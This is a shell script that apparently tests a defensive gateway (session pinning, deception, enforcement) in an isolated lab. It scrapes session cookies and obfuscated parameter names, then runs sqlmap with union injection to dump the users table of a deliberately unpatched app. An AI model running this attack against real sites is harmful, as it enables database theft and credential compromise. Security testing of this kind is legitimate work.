#!/bin/sh
# M5b sqlmap pass against the ALL door, run INSIDE the attacker container.
# Scope: only gateway_all by service name. No internet (noegress network, egress OFF).
# gateway_all = v2-buggy iso app (UNPATCHED raw-concat sink) behind SESSION_PINNING +
# DECEPTION + ENFORCE, UPSTREAM target_v2b_iso (broker password-free projection).
set -u
BASE=http://gateway_all:8080
W=/tmp/m5b_sql_$$
mkdir -p "$W"

parse_tokens() {
  python3 -I - "$1" <<'PY'
import re,sys
html=open(sys.argv[1]).read()
m=re.search(r"\?(s_[0-9a-f]+)=(s_[0-9a-f]+)&(s_[0-9a-f]+)=1", html)
page,lookup,idt=m.group(1),m.group(2),m.group(3)
print(page,lookup,idt)
PY
}

echo "################ M5b SQLMAP : ALL door ($BASE) ################"
echo "[stats BEFORE] $(curl -s $BASE/_gw/stats)"

# Map a fresh session like a scanner that reads the home page (dumb enumeration).
rm -f "$W/jar.txt"
curl -s -c "$W/jar.txt" "$BASE/index.php" > "$W/home.html"
SID=$(python3 -I - "$W/jar.txt" <<'PY'
import sys
for l in open(sys.argv[1]):
    if 'SID' in l:
        print(l.split()[-1]); break
PY
)
set -- $(parse_tokens "$W/home.html")
PAGE=$1; LOOKUP=$2; ID=$3
echo "[mapped] SID=$SID page=$PAGE lookup=$LOOKUP id=$ID"

URL="$BASE/index.php?$PAGE=$LOOKUP&$ID=1"
echo "[sqlmap target URL] $URL  (-p $ID)"

sqlmap -u "$URL" -p "$ID" \
  --cookie="SID=$SID" \
  --dbms=sqlite --technique=U --batch --flush-session \
  --dump -T users 2>&1 | tail -60

echo "[stats AFTER] $(curl -s $BASE/_gw/stats)"
echo "################ DONE ################"
rm -rf "$W"
